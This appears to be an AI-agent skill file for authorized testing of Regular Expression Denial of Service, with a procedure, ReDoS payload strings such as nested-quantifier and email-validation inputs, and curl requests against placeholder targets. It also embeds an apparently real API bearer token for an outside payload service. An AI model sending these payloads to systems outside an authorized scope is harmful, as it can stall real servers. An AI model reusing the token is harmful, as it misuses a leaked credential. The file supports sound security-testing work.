---
name: regex-dos
description: "Detect Regular Expression Denial of Service (ReDoS) via catastrophic backtracking in user-controlled input that reaches server-side regex engines."
---

## When to use

Use after loading the owning family playbook: [injection and SSRF family](../../injection-ssrf/SKILL.md).
Apply when user input is processed by server-side regex (search, validation, filtering).
Use when response times are measurable and a timing differential can confirm backtracking.
Target parameters that accept patterns, search terms, email addresses, or URL fragments.
Do not use for client-side-only regex or where input length is strictly capped below 20 characters.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Endpoint inventory of parameters processed by regex (search, filter, validate).
- Baseline response times for normal-length inputs.
- Known framework and language (Python re, Java Pattern, JavaScript RegExp, PHP preg).
- Maximum input length accepted by each parameter.
- An owned account for authenticated endpoints.
- Rate-limit and WAF posture for the target.
- Evidence storage with redaction rules.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n"` — log status and timing
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world ReDoS payloads and techniques:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"Regular Expression","limit":4}'
```

Search for real ReDoS reports on the target's stack:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/search_reports" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"query":"ReDoS regex denial","limit":5}'
```

## Procedure

1. **Identify regex-processed parameters.** Look for search, filter, validation, and pattern-match endpoints.
2. **Establish timing baseline.** Send a normal 10-character input and record response time three times.
3. **Test linear growth.** Send 20, 40, 80 character benign inputs and confirm linear time scaling.
4. **Inject evil pattern — nested quantifiers.** Send `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` where the regex expects `(a+)+$`.
5. **Inject evil pattern — alternation.** Send `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` targeting `(a|aa)+$`.
6. **Inject evil pattern — greedy dot-star.** Send `aaaaaaaaaaaaaaaaaaa!` targeting `(.*a){20}`.
7. **Inject email ReDoS.** Send `a]@a.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` for email validation regex.
8. **Inject URL ReDoS.** Send `http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.` for URL validation.
9. **Measure timing differential.** Compare evil input time to baseline; >2x confirms backtracking.
10. **Escalate length gradually.** Double input length and re-measure; exponential growth confirms ReDoS.
11. **Test negative control.** Send same-length benign input and confirm normal timing.
12. **Record the CPU impact.** Note if the response suggests thread blocking or timeout.
13. **Cap at proof.** Stop once exponential timing is proven; do not cause sustained outage.
14. **Trace the source.** Identify which regex pattern is vulnerable from error messages or docs.
15. **Assess impact.** Determine if a single request can block a worker thread for >5 seconds.
16. **Hand off.** Return to parent family, then to triage-validation.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Timing baseline — normal input

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  "https://TARGET/api/search?q=normaltext"
```

### Nested quantifier ReDoS — (a+)+$

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  "https://TARGET/api/search?q=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa%21"
```

### Email validation ReDoS

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"email":"a]@a.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!"}' \
  "https://TARGET/api/validate"
```

### JSON body — greedy dot-star ReDoS

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"pattern":"aaaaaaaaaaaaaaaaaaaaaaaaaaaa!"}' \
  "https://TARGET/api/filter"
```

### URL validation ReDoS

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"url":"http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa."}' \
  "https://TARGET/api/check-url"
```

## Evidence requirements

- Baseline timing for normal input (3 samples with mean and stddev).
- Evil input timing showing >2x differential (exponential growth across lengths).
- Negative control with same-length benign input at normal timing.
- The specific parameter and endpoint affected.
- Estimated maximum thread-blocking duration.
- Screenshot or log of timeout if triggered.

## Outputs and hand-off

Produce a finding note with:
- The vulnerable parameter and endpoint.
- Timing evidence (baseline vs evil at 2+ lengths).
- Negative control confirming the differential is regex-specific.
- Estimated impact (thread blocking duration, concurrent request effect).

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into sustained denial of service or resource exhaustion.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- OWASP ReDoS: https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS
